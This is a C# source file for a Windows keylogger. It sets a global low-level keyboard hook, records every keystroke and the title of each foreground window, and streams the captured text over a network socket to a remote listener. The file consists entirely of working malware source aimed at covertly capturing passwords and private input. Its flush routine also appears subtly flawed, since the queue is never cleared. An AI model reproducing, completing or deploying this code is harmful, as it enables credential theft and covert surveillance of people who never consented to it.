using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Windows.Forms;
using System.Net.Sockets;

public class KLog_7f3a {
    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x100;
    private const int WM_SYSKEYDOWN = 0x104;
    private const int WM_KEYUP = 0x101;
    private const int WM_SYSKEYUP = 0x105;
    private const int LLKHF_INJECTED = 0x10;
    private const int VK_SHIFT = 0x10;
    private const int VK_CONTROL = 0x11;
    private const int VK_MENU = 0x12;
    private const int VK_CAPITAL = 0x14;

    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    [StructLayout(LayoutKind.Sequential)]
    private struct KBDLLHOOKSTRUCT {
        public int vkCode; public int scanCode; public int flags;
        public int time; public IntPtr dwExtraInfo;
    }

    private static LowLevelKeyboardProc _proc = HookCallback;
    private static IntPtr _hookID = IntPtr.Zero;
    private static string _lastTitle = "";
    private static int _lastVk = 0;
    private static readonly Queue<string> _q = new Queue<string>();
    private static readonly object _qlock = new object();
    public static NetworkStream Stream;

    [DllImport("user32.dll")]
    static extern IntPtr SetWindowsHookEx(int id, LowLevelKeyboardProc lpfn, IntPtr hMod, uint tid);
    [DllImport("user32.dll")] static extern bool UnhookWindowsHookEx(IntPtr hhk);
    [DllImport("user32.dll")] static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("kernel32.dll")] static extern IntPtr GetModuleHandle(string n);
    [DllImport("user32.dll")] static extern IntPtr GetForegroundWindow();
    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);
    [DllImport("user32.dll")] static extern short GetKeyState(int vk);
    [DllImport("user32.dll")]
    static extern int ToUnicodeEx(uint vk, uint sc, byte[] state, StringBuilder buf, int cch, uint flags, IntPtr hkl);
    [DllImport("user32.dll")] static extern IntPtr GetKeyboardLayout(uint tid);
    [DllImport("user32.dll")] static extern bool GetKeyboardState(byte[] state);

    private static void Enqueue(string s) { lock (_qlock) _q.Enqueue(s); }

    private static void Flusher() {
        while (true) {
            string batch = null;
            lock (_qlock) if (_q.Count > 0) batch = string.Concat(_q);
            if (batch != null && Stream != null) {
                try {
                    byte[] b = Encoding.UTF8.GetBytes(batch);
                    Stream.Write(b, 0, b.Length);
                    Stream.Flush();
                } catch { }
            }
            Thread.Sleep(250);
        }
    }

    private static bool IsDown(int vk) { return (GetKeyState(vk) & 0x8000) != 0; }

    private static string Mods() {
        string m = "";
        if (IsDown(VK_CONTROL)) m += "Ctrl+";
        if (IsDown(VK_MENU)) m += "Alt+";
        if (IsDown(VK_SHIFT)) m += "Shift+";
        return m;
    }

    private static string KeyName(int vk) {
        switch (vk) {
            case 0x08: return "Backspace";
            case 0x09: return "Tab";
            case 0x0D: return "Enter";
            case 0x1B: return "Esc";
            case 0x20: return "Space";
            case 0x21: return "PageUp";
            case 0x22: return "PageDown";
            case 0x23: return "End";
            case 0x24: return "Home";
            case 0x25: return "Left";
            case 0x26: return "Up";
            case 0x27: return "Right";
            case 0x28: return "Down";
            case 0x2D: return "Insert";
            case 0x2E: return "Delete";
            case 0x5B: return "LWin";
            case 0x5C: return "RWin";
            case 0x90: return "NumLock";
            case 0x91: return "ScrollLock";
            case 0xA0: return "LShift";
            case 0xA1: return "RShift";
            case 0xA2: return "LCtrl";
            case 0xA3: return "RCtrl";
            case 0xA4: return "LAlt";
            case 0xA5: return "RAlt";
        }
        if (vk >= 0x70 && vk <= 0x87) return "F" + (vk - 0x6F);
        return "VK_" + vk.ToString("X2");
    }

    private static string CharFor(int vk, int sc) {
        byte[] state = new byte[256];
        GetKeyboardState(state);
        StringBuilder sb = new StringBuilder(8);
        int n = ToUnicodeEx((uint)vk, (uint)sc, state, sb, sb.Capacity, 0, GetKeyboardLayout(0));
        if (n > 0) return sb.ToString(0, n);
        return null;
    }

    private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam) {
        if (nCode < 0) return CallNextHookEx(_hookID, nCode, wParam, lParam);

        int msg = wParam.ToInt32();
        var kb = (KBDLLHOOKSTRUCT)Marshal.PtrToStructure(lParam, typeof(KBDLLHOOKSTRUCT));

        if (msg == WM_KEYUP || msg == WM_SYSKEYUP) {
            _lastVk = 0;
            return CallNextHookEx(_hookID, nCode, wParam, lParam);
        }
        if (msg != WM_KEYDOWN && msg != WM_SYSKEYDOWN)
            return CallNextHookEx(_hookID, nCode, wParam, lParam);
        if ((kb.flags & LLKHF_INJECTED) != 0)
            return CallNextHookEx(_hookID, nCode, wParam, lParam);

        int vk = kb.vkCode;
        if (vk == _lastVk) return CallNextHookEx(_hookID, nCode, wParam, lParam);
        _lastVk = vk;

        if (vk == VK_CONTROL || vk == VK_MENU || vk == VK_SHIFT || vk == VK_CAPITAL ||
            vk == 0xA0 || vk == 0xA1 || vk == 0xA2 || vk == 0xA3 || vk == 0xA4 || vk == 0xA5)
            return CallNextHookEx(_hookID, nCode, wParam, lParam);

        string mods = Mods();
        string output;

        if (mods.Length > 0) {
            output = "[" + mods + KeyName(vk) + "]";
        } else {
            string ch = CharFor(vk, kb.scanCode);
            if (ch != null && ch.Length > 0 && ch[0] >= 0x20) {
                output = ch;
            } else {
                output = "[" + KeyName(vk) + "]";
            }
        }

        Enqueue(output);
        return CallNextHookEx(_hookID, nCode, wParam, lParam);
    }

    private static void WindowWatcher() {
        while (true) {
            try {
                IntPtr h = GetForegroundWindow();
                if (h != IntPtr.Zero) {
                    StringBuilder sb = new StringBuilder(512);
                    GetWindowText(h, sb, 512);
                    string title = sb.ToString();
                    if (title.Length > 0 && title != _lastTitle) {
                        _lastTitle = title;
                        Thread.Sleep(150);
                        Enqueue("\n[WINDOW] " + title + "\n");
                    }
                }
            } catch { }
            Thread.Sleep(500);
        }
    }

    public static void Start() {
        var flusher = new Thread(Flusher);
        flusher.IsBackground = true;
        flusher.Start();

        var watcher = new Thread(WindowWatcher);
        watcher.IsBackground = true;
        watcher.Start();

        _hookID = SetWindowsHookEx(WH_KEYBOARD_LL, _proc, GetModuleHandle(null), 0);
        if (_hookID == IntPtr.Zero)
            throw new Exception("Hook failed: " + Marshal.GetLastWin32Error());

        Application.Run();
        UnhookWindowsHookEx(_hookID);
    }
}